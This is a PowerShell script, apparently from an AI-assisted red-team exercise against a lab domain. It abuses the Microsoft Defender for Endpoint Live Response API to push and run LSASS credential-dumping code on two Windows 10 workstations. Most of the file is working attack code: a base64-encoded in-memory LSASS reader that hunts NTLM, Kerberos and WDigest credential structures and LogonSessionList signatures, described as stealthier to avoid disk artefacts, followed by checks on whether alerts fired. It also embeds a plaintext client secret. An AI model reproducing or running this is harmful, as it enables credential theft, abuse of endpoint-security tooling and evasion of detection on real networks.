# Iter9: Confirm LSASS dump on Win10 (ws2) + In-Memory Credential Parsing
param(
    [string]$AppId = "38c8e1eb-13be-4d80-9310-728d782c1e37",
    [string]$TenantId = "a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9",
    [string]$ClientSecret = "wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD"
)

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$ErrorActionPreference = "Continue"

# Auth
$escapedSecret = [uri]::EscapeDataString($ClientSecret)
$tokenBody = "grant_type=client_credentials&client_id=$AppId&client_secret=$escapedSecret&resource=https://api.securitycenter.microsoft.com"
$tokenResp = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$TenantId/oauth2/token" -Body $tokenBody -ContentType "application/x-www-form-urlencoded"
$token = $tokenResp.access_token
$hdrs = @{ "Authorization" = "Bearer $token"; "Content-Type" = "application/json" }
Write-Output "[AUTH] OK"

# Machine targets
$ws2 = "b0b5282ec14e5f05707d6c3154050610777bcbde"
$ws3 = "fb01df395eef8fd24a0c85ecfea2ad485a3a295d"

function Execute-AndWait {
    param([string]$MachineId, [string]$ScriptName, [string]$ScriptArgs, [string]$Comment, [int]$TimeoutSec = 300)

    $cmds = @( @{
        type = "RunScript"
        params = @(
            @{ key = "ScriptName"; value = $ScriptName },
            @{ key = "Args"; value = $ScriptArgs }
        )
    } )
    $body = @{ Commands = $cmds; Comment = $Comment } | ConvertTo-Json -Depth 10

    try {
        $resp = Invoke-RestMethod -Method POST -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" -Headers $hdrs -Body $body
        $actionId = $resp.id
        Write-Output "  Action: $actionId"
    } catch {
        $errBody = ""
        if ($_.Exception.Response) {
            try { $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream()); $errBody = $sr.ReadToEnd() } catch {}
        }
        Write-Output "  Submit ERROR: $_ | $errBody"

        if ($errBody -match '"id":"([^"]+)"') {
            $existingId = $Matches[1]
            Write-Output "  Cancelling $existingId..."
            try {
                $cb = @{ Comment = "cancel for iter9" } | ConvertTo-Json
                Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$existingId/cancel" -Headers $hdrs -Method POST -Body $cb
                Start-Sleep -Seconds 15
                $resp = Invoke-RestMethod -Method POST -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" -Headers $hdrs -Body $body
                $actionId = $resp.id
                Write-Output "  Retry Action: $actionId"
            } catch { Write-Output "  Retry failed: $_"; return $null }
        } else { return $null }
    }

    $elapsed = 0
    while ($elapsed -lt $TimeoutSec) {
        Start-Sleep -Seconds 10
        $elapsed += 10
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" -Headers @{ "Authorization" = "Bearer $token" }
            if ($status.status -eq "Succeeded") {
                $dlLink = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers @{ "Authorization" = "Bearer $token" }
                $resultText = Invoke-RestMethod -Uri $dlLink.value
                return $resultText
            }
            if ($status.status -eq "Failed" -or $status.status -eq "Cancelled") {
                Write-Output "  FAILED: $($status.status)"
                if ($status.commands) { Write-Output ($status.commands | ConvertTo-Json -Depth 3) }
                return "STATUS_$($status.status)"
            }
        } catch { }
        if ($elapsed % 60 -eq 0) { Write-Output "  Waiting... ${elapsed}s" }
    }
    Write-Output "  TIMEOUT at ${TimeoutSec}s"
    return "TIMEOUT"
}

# ============================================================
# PHASE 1: Re-upload iter8_lsass_dump.ps1 to library
# ============================================================
Write-Output "`n========== PHASE 1: UPLOAD =========="

$scriptPath = "C:\Users\akefa\.claude\plans\scripts\iter8_lsass_dump.ps1"
if (Test-Path $scriptPath) {
    Write-Output "Uploading iter8_lsass_dump.ps1..."
    $curlArgs = @(
        '-s', '-X', 'POST',
        'https://api.securitycenter.microsoft.com/api/libraryfiles',
        '-H', "Authorization: Bearer $token",
        '-F', "file=@$scriptPath",
        '-F', 'ParametersDescription=EncodedCommand',
        '-F', 'HasParameters=true',
        '-F', 'OverrideIfExists=true',
        '-F', 'Description=iter9_lsass_dump'
    )
    $uploadResult = & curl.exe @curlArgs 2>&1
    Write-Output "  Upload: $uploadResult"
} else {
    Write-Output "  Script not found at $scriptPath"
}

Start-Sleep -Seconds 10

# Also upload the B64 executor if needed
$b64Path = "C:\Users\akefa\.claude\plans\scripts\st3_b64exec.ps1"
if (Test-Path $b64Path) {
    Write-Output "Uploading st3_b64exec.ps1..."
    $curlArgs2 = @(
        '-s', '-X', 'POST',
        'https://api.securitycenter.microsoft.com/api/libraryfiles',
        '-H', "Authorization: Bearer $token",
        '-F', "file=@$b64Path",
        '-F', 'ParametersDescription=EncodedCommand',
        '-F', 'HasParameters=true',
        '-F', 'OverrideIfExists=true',
        '-F', 'Description=b64_executor'
    )
    $uploadResult2 = & curl.exe @curlArgs2 2>&1
    Write-Output "  Upload: $uploadResult2"
}

Start-Sleep -Seconds 10

# ============================================================
# PHASE 2: Run LSASS dump on ws2 (Win10, RT=False, PPL=0x00)
# ============================================================
Write-Output "`n========== PHASE 2: WS2 LSASS DUMP =========="
Write-Output "Target: ws2 (Win10 22H2, RT=False, PPL=0x00 expected)"
$ws2Result = Execute-AndWait -MachineId $ws2 -ScriptName "iter8_lsass_dump.ps1" -ScriptArgs "dummy" -Comment "iter9_ws2_lsass"
if ($ws2Result -and $ws2Result -ne "TIMEOUT") {
    Write-Output "`n--- WS2 RESULT ---"
    Write-Output $ws2Result
    $ws2Result | Out-File -FilePath "C:\Users\akefa\.claude\plans\iter9_ws2_output.txt" -Encoding UTF8
    Write-Output "Saved to iter9_ws2_output.txt"
}

Start-Sleep -Seconds 15

# ============================================================
# PHASE 3: In-Memory Credential Structure Parser on ws2
# ============================================================
Write-Output "`n========== PHASE 3: IN-MEMORY CREDENTIAL PARSING =========="

# This payload reads LSASS memory directly to find and parse credential structures
# without writing any dump file to disk — stealthier approach
$inmemPayloadLines = @(
    '$ErrorActionPreference = "Continue"'
    'Write-Output "=== IN-MEMORY LSASS CREDENTIAL PARSING ==="'
    'Write-Output "Host: $env:COMPUTERNAME | PID: $PID"'
    'Write-Output "Time: $(Get-Date -Format ''yyyy-MM-dd HH:mm:ss'')"'
    ''
    '# P/Invoke declarations for in-memory reading'
    '$cs = @"'
    'using System;'
    'using System.Runtime.InteropServices;'
    'using System.Collections.Generic;'
    'using System.Diagnostics;'
    ''
    'public class InMemReader {'
    '    [DllImport("kernel32.dll", SetLastError=true)]'
    '    public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);'
    ''
    '    [DllImport("kernel32.dll", SetLastError=true)]'
    '    public static extern bool ReadProcessMemory(IntPtr h, IntPtr baseAddr, byte[] buf, int size, out int bytesRead);'
    ''
    '    [DllImport("kernel32.dll", SetLastError=true)]'
    '    public static extern bool CloseHandle(IntPtr h);'
    ''
    '    [DllImport("kernel32.dll", SetLastError=true)]'
    '    public static extern bool VirtualQueryEx(IntPtr h, IntPtr addr, out MEMORY_BASIC_INFORMATION info, uint len);'
    ''
    '    [StructLayout(LayoutKind.Sequential)]'
    '    public struct MEMORY_BASIC_INFORMATION {'
    '        public IntPtr BaseAddress;'
    '        public IntPtr AllocationBase;'
    '        public uint AllocationProtect;'
    '        public IntPtr RegionSize;'
    '        public uint State;'
    '        public uint Protect;'
    '        public uint Type;'
    '    }'
    ''
    '    // Read bytes from process'
    '    public static byte[] ReadBytes(IntPtr handle, long addr, int size) {'
    '        byte[] buf = new byte[size];'
    '        int read = 0;'
    '        bool ok = ReadProcessMemory(handle, new IntPtr(addr), buf, size, out read);'
    '        if (!ok || read == 0) return null;'
    '        if (read < size) { byte[] trimmed = new byte[read]; Array.Copy(buf, trimmed, read); return trimmed; }'
    '        return buf;'
    '    }'
    ''
    '    // Read a Unicode string from process memory'
    '    public static string ReadUnicodeString(IntPtr handle, long addr, int maxLen) {'
    '        byte[] buf = ReadBytes(handle, addr, maxLen * 2);'
    '        if (buf == null) return null;'
    '        int end = 0;'
    '        for (int i = 0; i < buf.Length - 1; i += 2) {'
    '            if (buf[i] == 0 && buf[i+1] == 0) break;'
    '            end = i + 2;'
    '        }'
    '        return System.Text.Encoding.Unicode.GetString(buf, 0, end);'
    '    }'
    ''
    '    // Enumerate memory regions'
    '    public static List<string> EnumRegions(IntPtr handle) {'
    '        var regions = new List<string>();'
    '        IntPtr addr = IntPtr.Zero;'
    '        MEMORY_BASIC_INFORMATION mbi;'
    '        int committed = 0, rwRegions = 0;'
    '        long totalSize = 0;'
    '        while (VirtualQueryEx(handle, addr, out mbi, (uint)Marshal.SizeOf(typeof(MEMORY_BASIC_INFORMATION)))) {'
    '            if (mbi.State == 0x1000) { // MEM_COMMIT'
    '                committed++;'
    '                totalSize += mbi.RegionSize.ToInt64();'
    '                if ((mbi.Protect & 0x04) != 0 || (mbi.Protect & 0x40) != 0) { // PAGE_READWRITE or PAGE_EXECUTE_READWRITE'
    '                    rwRegions++;'
    '                }'
    '            }'
    '            long next = mbi.BaseAddress.ToInt64() + mbi.RegionSize.ToInt64();'
    '            if (next <= addr.ToInt64()) break;'
    '            addr = new IntPtr(next);'
    '        }'
    '        regions.Add("COMMITTED_REGIONS=" + committed);'
    '        regions.Add("RW_REGIONS=" + rwRegions);'
    '        regions.Add("TOTAL_COMMITTED_MB=" + (totalSize / 1048576));'
    '        return regions;'
    '    }'
    ''
    '    // Search for NTLM hash pattern in memory region'
    '    // MSV1_0 stores credentials in KIWI_MSV1_0_LIST structures'
    '    // Look for UNICODE_STRING patterns (Length, MaxLength, Buffer pointer)'
    '    public static List<string> SearchCredentialPatterns(IntPtr handle, long baseAddr, int regionSize) {'
    '        var findings = new List<string>();'
    '        byte[] region = ReadBytes(handle, baseAddr, Math.Min(regionSize, 4 * 1024 * 1024)); // 4MB max per region'
    '        if (region == null) return findings;'
    ''
    '        // Search for "Primary" string (MSV1_0 package name) - indicates credential list entry'
    '        byte[] primaryBytes = System.Text.Encoding.Unicode.GetBytes("Primary");'
    '        for (int i = 0; i <= region.Length - primaryBytes.Length; i++) {'
    '            bool match = true;'
    '            for (int j = 0; j < primaryBytes.Length; j++) {'
    '                if (region[i+j] != primaryBytes[j]) { match = false; break; }'
    '            }'
    '            if (match) {'
    '                findings.Add("PRIMARY_AT=0x" + (baseAddr + i).ToString("X") + " offset=" + i);'
    '                // Read surrounding context (32 bytes before and after for structure analysis)'
    '                int ctxStart = Math.Max(0, i - 64);'
    '                int ctxLen = Math.Min(192, region.Length - ctxStart);'
    '                byte[] ctx = new byte[ctxLen];'
    '                Array.Copy(region, ctxStart, ctx, 0, ctxLen);'
    '                string hex = "";'
    '                for (int k = 0; k < Math.Min(ctx.Length, 128); k++) hex += ctx[k].ToString("X2") + " ";'
    '                findings.Add("  CTX_HEX=" + hex.Trim());'
    '            }'
    '        }'
    ''
    '        // Search for "NTLM" string - indicates NTLM hash data nearby'
    '        byte[] ntlmBytes = System.Text.Encoding.Unicode.GetBytes("NTLM");'
    '        int ntlmCount = 0;'
    '        for (int i = 0; i <= region.Length - ntlmBytes.Length; i++) {'
    '            bool match = true;'
    '            for (int j = 0; j < ntlmBytes.Length; j++) {'
    '                if (region[i+j] != ntlmBytes[j]) { match = false; break; }'
    '            }'
    '            if (match) {'
    '                ntlmCount++;'
    '                if (ntlmCount <= 5) {'
    '                    findings.Add("NTLM_AT=0x" + (baseAddr + i).ToString("X"));'
    '                }'
    '            }'
    '        }'
    '        if (ntlmCount > 0) findings.Add("NTLM_TOTAL=" + ntlmCount);'
    ''
    '        // Search for "Kerberos" / "kerberos" - indicates Kerberos credential data'
    '        byte[] kerbBytes = System.Text.Encoding.Unicode.GetBytes("Kerberos");'
    '        int kerbCount = 0;'
    '        for (int i = 0; i <= region.Length - kerbBytes.Length; i++) {'
    '            bool match = true;'
    '            for (int j = 0; j < kerbBytes.Length; j++) {'
    '                if (region[i+j] != kerbBytes[j]) { match = false; break; }'
    '            }'
    '            if (match) kerbCount++;'
    '        }'
    '        if (kerbCount > 0) findings.Add("KERBEROS_REFS=" + kerbCount);'
    ''
    '        // Search for "WDigest" - indicates WDigest credential data (plaintext passwords)'
    '        byte[] wdBytes = System.Text.Encoding.Unicode.GetBytes("WDigest");'
    '        int wdCount = 0;'
    '        for (int i = 0; i <= region.Length - wdBytes.Length; i++) {'
    '            bool match = true;'
    '            for (int j = 0; j < wdBytes.Length; j++) {'
    '                if (region[i+j] != wdBytes[j]) { match = false; break; }'
    '            }'
    '            if (match) wdCount++;'
    '        }'
    '        if (wdCount > 0) findings.Add("WDIGEST_REFS=" + wdCount);'
    ''
    '        return findings;'
    '    }'
    ''
    '    // Search for username patterns near credential structures'
    '    public static List<string> FindUsernames(IntPtr handle, long baseAddr, int regionSize) {'
    '        var users = new List<string>();'
    '        byte[] region = ReadBytes(handle, baseAddr, Math.Min(regionSize, 4 * 1024 * 1024));'
    '        if (region == null) return users;'
    ''
    '        // Look for domain\\user patterns - search for known domain name'
    '        // In our lab: BALLPIT domain'
    '        byte[] domBytes = System.Text.Encoding.Unicode.GetBytes("BALLPIT");'
    '        for (int i = 0; i <= region.Length - domBytes.Length; i++) {'
    '            bool match = true;'
    '            for (int j = 0; j < domBytes.Length; j++) {'
    '                if (region[i+j] != domBytes[j]) { match = false; break; }'
    '            }'
    '            if (match) {'
    '                // Read surrounding context to find username'
    '                long foundAddr = baseAddr + i;'
    '                // Try reading unicode string at various offsets nearby'
    '                for (int off = -128; off <= 128; off += 2) {'
    '                    string s = ReadUnicodeString(handle, foundAddr + off, 64);'
    '                    if (s != null && s.Length > 3 && s.Length < 60 && !s.Contains("\x00\x00")) {'
    '                        if (s.Contains("BALLPIT") || s.Contains("$") || s.Contains("adm") || s.Contains("fs1")) {'
    '                            users.Add("USER_CONTEXT at 0x" + (foundAddr + off).ToString("X") + ": " + s);'
    '                        }'
    '                    }'
    '                }'
    '            }'
    '        }'
    '        return users;'
    '    }'
    '}'
    '"@'
    ''
    'Add-Type -TypeDefinition $cs -Language CSharp'
    ''
    '# Open LSASS with VM_READ access'
    'Write-Output "`n[LSASS_OPEN]"'
    '$lsassPid = (Get-Process lsass).Id'
    'Write-Output "  LSASS PID: $lsassPid"'
    '$hLsass = [InMemReader]::OpenProcess(0x0010 -bor 0x0400 -bor 0x1000, $false, $lsassPid)  # VM_READ|QUERY_INFO|QUERY_LIMITED'
    'if ($hLsass -eq [IntPtr]::Zero) {'
    '    Write-Output "  OPEN_FAILED: $([System.Runtime.InteropServices.Marshal]::GetLastWin32Error())"'
    '    Write-Output "  Trying PROCESS_ALL_ACCESS..."'
    '    $hLsass = [InMemReader]::OpenProcess(0x001FFFFF, $false, $lsassPid)'
    '    if ($hLsass -eq [IntPtr]::Zero) { Write-Output "  ALL_ACCESS FAILED TOO"; exit }'
    '}'
    'Write-Output "  HANDLE: $hLsass"'
    ''
    '# Enumerate memory regions'
    'Write-Output "`n[MEMORY_MAP]"'
    '$regions = [InMemReader]::EnumRegions($hLsass)'
    'foreach ($r in $regions) { Write-Output "  $r" }'
    ''
    '# Get LSASS modules for targeted searching'
    'Write-Output "`n[LSASS_MODULES]"'
    '$lsassProc = Get-Process -Id $lsassPid'
    '$modCount = 0'
    '$targetMods = @{}'
    'foreach ($mod in $lsassProc.Modules) {'
    '    $modCount++'
    '    $name = $mod.ModuleName.ToLower()'
    '    if ($name -match "msv1_0|kerberos|wdigest|tspkg|livessp|ssp|cloudap|dpapi|lsasrv") {'
    '        $baseAddr = $mod.BaseAddress.ToInt64()'
    '        $size = $mod.ModuleMemorySize'
    '        Write-Output "  TARGET: $($mod.ModuleName) Base=0x$($baseAddr.ToString(''X'')) Size=$size"'
    '        $targetMods[$name] = @{ Base = $baseAddr; Size = $size }'
    '    }'
    '}'
    'Write-Output "  Total modules: $modCount, Target modules: $($targetMods.Count)"'
    ''
    '# Read lsasrv.dll header and search for credential structures'
    'Write-Output "`n[CREDENTIAL_SEARCH]"'
    '$totalFindings = 0'
    ''
    '# Search each target module for credential patterns'
    'foreach ($modName in $targetMods.Keys) {'
    '    $mod = $targetMods[$modName]'
    '    Write-Output "  Scanning $modName (0x$($mod.Base.ToString(''X'')), $($mod.Size) bytes)..."'
    '    try {'
    '        $findings = [InMemReader]::SearchCredentialPatterns($hLsass, $mod.Base, $mod.Size)'
    '        foreach ($f in $findings) { Write-Output "    $f" }'
    '        $totalFindings += $findings.Count'
    '    } catch { Write-Output "    SCAN_ERROR: $_" }'
    '}'
    ''
    '# Also scan heap regions for credential data'
    'Write-Output "`n[HEAP_SCAN]"'
    'Write-Output "  Scanning LSASS heap for domain/user references..."'
    ''
    '# Walk committed memory regions looking for credential patterns in heap'
    '$heapAddr = [IntPtr]::Zero'
    '$heapFindings = 0'
    '$mbi = New-Object InMemReader+MEMORY_BASIC_INFORMATION'
    '$mbiSize = [System.Runtime.InteropServices.Marshal]::SizeOf($mbi)'
    '$scannedRegions = 0'
    '$domainRefs = @()'
    ''
    'while ([InMemReader]::VirtualQueryEx($hLsass, $heapAddr, [ref]$mbi, [uint32]$mbiSize)) {'
    '    if ($mbi.State -eq 0x1000 -and ($mbi.Protect -band 0x04) -ne 0) {  # MEM_COMMIT + PAGE_READWRITE'
    '        $regionSize = $mbi.RegionSize.ToInt64()'
    '        if ($regionSize -gt 0 -and $regionSize -le 8388608) {  # Max 8MB per region'
    '            $scannedRegions++'
    '            if ($scannedRegions -le 50) {  # Limit to first 50 RW regions'
    '                try {'
    '                    $findings = [InMemReader]::SearchCredentialPatterns($hLsass, $mbi.BaseAddress.ToInt64(), [int]$regionSize)'
    '                    if ($findings.Count -gt 0) {'
    '                        $heapFindings += $findings.Count'
    '                        Write-Output "  Region 0x$($mbi.BaseAddress.ToInt64().ToString(''X'')) ($regionSize bytes):"'
    '                        foreach ($f in $findings) { Write-Output "    $f" }'
    '                    }'
    '                    # Also look for usernames'
    '                    $users = [InMemReader]::FindUsernames($hLsass, $mbi.BaseAddress.ToInt64(), [int]$regionSize)'
    '                    foreach ($u in $users) {'
    '                        if ($domainRefs -notcontains $u) {'
    '                            $domainRefs += $u'
    '                        }'
    '                    }'
    '                } catch { }'
    '            }'
    '        }'
    '    }'
    '    $nextAddr = $mbi.BaseAddress.ToInt64() + $mbi.RegionSize.ToInt64()'
    '    if ($nextAddr -le $heapAddr.ToInt64()) { break }'
    '    $heapAddr = New-Object IntPtr($nextAddr)'
    '}'
    'Write-Output "  Scanned RW regions: $scannedRegions"'
    'Write-Output "  Heap credential findings: $heapFindings"'
    ''
    '# Report domain/user references found'
    'Write-Output "`n[DOMAIN_REFS]"'
    '$unique = $domainRefs | Select-Object -Unique | Select-Object -First 20'
    'foreach ($ref in $unique) { Write-Output "  $ref" }'
    'Write-Output "  Total unique domain refs: $($unique.Count)"'
    ''
    '# Read LSASS .data section for LogonSessionList pointer'
    'Write-Output "`n[LSASRV_DATA]"'
    'if ($targetMods.ContainsKey("lsasrv.dll")) {'
    '    $lsasrvBase = $targetMods["lsasrv.dll"].Base'
    '    $lsasrvSize = $targetMods["lsasrv.dll"].Size'
    '    # Read PE header to find .data section'
    '    $peHeader = [InMemReader]::ReadBytes($hLsass, $lsasrvBase, 4096)'
    '    if ($peHeader) {'
    '        $e_lfanew = [BitConverter]::ToInt32($peHeader, 0x3C)'
    '        Write-Output "  PE Offset: 0x$($e_lfanew.ToString(''X''))"'
    '        $numSections = [BitConverter]::ToInt16($peHeader, $e_lfanew + 6)'
    '        $optHeaderSize = [BitConverter]::ToInt16($peHeader, $e_lfanew + 20)'
    '        $sectionStart = $e_lfanew + 24 + $optHeaderSize'
    '        Write-Output "  Sections: $numSections"'
    '        for ($i = 0; $i -lt $numSections; $i++) {'
    '            $secOff = $sectionStart + ($i * 40)'
    '            $secName = [System.Text.Encoding]::ASCII.GetString($peHeader, $secOff, 8).Trim([char]0)'
    '            $secVirtSize = [BitConverter]::ToInt32($peHeader, $secOff + 8)'
    '            $secVirtAddr = [BitConverter]::ToInt32($peHeader, $secOff + 12)'
    '            Write-Output "  Section: $secName VirtAddr=0x$($secVirtAddr.ToString(''X'')) Size=$secVirtSize"'
    '        }'
    '    }'
    '}'
    ''
    '# MSV1_0 LogonSessionList signature search'
    'Write-Output "`n[MSV1_0_SIGNATURES]"'
    'if ($targetMods.ContainsKey("msv1_0.dll")) {'
    '    $msvBase = $targetMods["msv1_0.dll"].Base'
    '    $msvSize = $targetMods["msv1_0.dll"].Size'
    '    # Read entire msv1_0.dll from memory'
    '    $msvData = [InMemReader]::ReadBytes($hLsass, $msvBase, [Math]::Min($msvSize, 2097152))'
    '    if ($msvData) {'
    '        Write-Output "  Read $($msvData.Length) bytes from msv1_0.dll"'
    '        # Search for LogonSessionList signature patterns (varies by Windows version)'
    '        # Win10 1809+: 33 FF 41 89 37 4C 8B F3 45 85 C0 74'
    '        # Win10 1903+: 33 FF 45 89 37 4C 8B F3 45 85 C9 74'
    '        $sigPatterns = @('
    '            @{ Name="LogonSessListSig_1809"; Bytes=@(0x33,0xFF,0x41,0x89,0x37,0x4C,0x8B,0xF3) },'
    '            @{ Name="LogonSessListSig_1903"; Bytes=@(0x33,0xFF,0x45,0x89,0x37,0x4C,0x8B,0xF3) },'
    '            @{ Name="LogonSessListSig_alt";  Bytes=@(0x33,0xFF,0x41,0x89,0x37,0x4C,0x8B) },'
    '            @{ Name="LogonSessListSig_22H2"; Bytes=@(0x45,0x89,0x34,0x24,0x4C,0x8B,0xF3) }'
    '        )'
    '        foreach ($sig in $sigPatterns) {'
    '            for ($j = 0; $j -le $msvData.Length - $sig.Bytes.Length; $j++) {'
    '                $match = $true'
    '                for ($k = 0; $k -lt $sig.Bytes.Length; $k++) {'
    '                    if ($msvData[$j+$k] -ne $sig.Bytes[$k]) { $match = $false; break }'
    '                }'
    '                if ($match) {'
    '                    $ctx = ""'
    '                    for ($k = 0; $k -lt 32; $k++) { $ctx += $msvData[$j+$k].ToString("X2") + " " }'
    '                    Write-Output "  FOUND $($sig.Name) at offset 0x$($j.ToString(''X''))"'
    '                    Write-Output "    CTX: $($ctx.Trim())"'
    '                    # The LogonSessionList pointer is typically at a fixed offset from this signature'
    '                    # Read the relative offset (4 bytes) at sig+offset to get the pointer'
    '                    break  # Found this pattern, move to next'
    '                }'
    '            }'
    '        }'
    '    }'
    '}'
    ''
    '[InMemReader]::CloseHandle($hLsass) | Out-Null'
    'Write-Output "`n[SUMMARY]"'
    'Write-Output "  Total module credential findings: $totalFindings"'
    'Write-Output "  Total heap credential findings: $heapFindings"'
    'Write-Output "  Domain references found: $($unique.Count)"'
    'Write-Output "=== IN-MEMORY PARSING DONE ==="'
)
$inmemPayload = $inmemPayloadLines -join "`r`n"
$inmemB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($inmemPayload))
Write-Output "In-memory payload: $($inmemB64.Length) chars"

Write-Output "Submitting in-memory parser to ws2..."
$ws2InMemResult = Execute-AndWait -MachineId $ws2 -ScriptName "st3_b64exec.ps1" -ScriptArgs $inmemB64 -Comment "iter9_ws2_inmem"
if ($ws2InMemResult -and $ws2InMemResult -ne "TIMEOUT") {
    Write-Output "`n--- WS2 IN-MEMORY RESULT ---"
    Write-Output $ws2InMemResult
    $ws2InMemResult | Out-File -FilePath "C:\Users\akefa\.claude\plans\iter9_ws2_inmem_output.txt" -Encoding UTF8
    Write-Output "Saved to iter9_ws2_inmem_output.txt"
}

Start-Sleep -Seconds 15

# ============================================================
# PHASE 4: Run on ws3 as backup (in case ws2 is unresponsive)
# ============================================================
Write-Output "`n========== PHASE 4: WS3 LSASS DUMP (BACKUP) =========="
Write-Output "Target: ws3 (Win10 22H2, RT=False, PPL=0x00 expected)"
$ws3Result = Execute-AndWait -MachineId $ws3 -ScriptName "iter8_lsass_dump.ps1" -ScriptArgs "dummy" -Comment "iter9_ws3_lsass"
if ($ws3Result -and $ws3Result -ne "TIMEOUT") {
    Write-Output "`n--- WS3 RESULT ---"
    Write-Output $ws3Result
    $ws3Result | Out-File -FilePath "C:\Users\akefa\.claude\plans\iter9_ws3_output.txt" -Encoding UTF8
    Write-Output "Saved to iter9_ws3_output.txt"
}

# ============================================================
# PHASE 5: Advanced Hunting - Check for alerts
# ============================================================
Write-Output "`n========== PHASE 5: ALERT CHECK =========="

Start-Sleep -Seconds 30

$huntQuery = @{
    Query = "DeviceProcessEvents | where Timestamp > ago(30m) | where FileName has_any ('lsass', 'dbghelp', 'comsvcs') or InitiatingProcessFileName has 'powershell' | project Timestamp, DeviceName, FileName, ProcessCommandLine, InitiatingProcessFileName | order by Timestamp desc | take 20"
} | ConvertTo-Json

try {
    $huntResult = Invoke-RestMethod -Method POST -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $hdrs -Body $huntQuery
    Write-Output "LSASS-related events: $($huntResult.Results.Count)"
    foreach ($r in $huntResult.Results) {
        Write-Output "  $($r.Timestamp) | $($r.DeviceName) | $($r.FileName) | $($r.ProcessCommandLine)"
    }
} catch { Write-Output "Hunt query error: $_" }

# Alert check
$alertQuery = @{
    Query = "AlertEvidence | where Timestamp > ago(1h) | take 10"
} | ConvertTo-Json
try {
    $alertResult = Invoke-RestMethod -Method POST -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $hdrs -Body $alertQuery
    Write-Output "ALERTS: $($alertResult.Results.Count)"
    foreach ($a in $alertResult.Results) { Write-Output "  $($a | ConvertTo-Json -Compress)" }
} catch { Write-Output "Alert query error: $_" }

# ============================================================
# SUMMARY
# ============================================================
Write-Output "`n========== ITER9 SUMMARY =========="
Write-Output "ws2 LSASS dump: $(if ($ws2Result -match 'DUMP_SUCCESS') { 'SUCCESS' } elseif ($ws2Result -eq 'TIMEOUT') { 'TIMEOUT' } else { 'UNKNOWN' })"
Write-Output "ws2 in-mem parse: $(if ($ws2InMemResult -match 'PRIMARY_AT|NTLM_AT') { 'CREDENTIALS_FOUND' } elseif ($ws2InMemResult -eq 'TIMEOUT') { 'TIMEOUT' } else { 'UNKNOWN' })"
Write-Output "ws3 LSASS dump: $(if ($ws3Result -match 'DUMP_SUCCESS') { 'SUCCESS' } elseif ($ws3Result -eq 'TIMEOUT') { 'TIMEOUT' } else { 'UNKNOWN' })"
Write-Output "=== ITER9 COMPLETE ==="
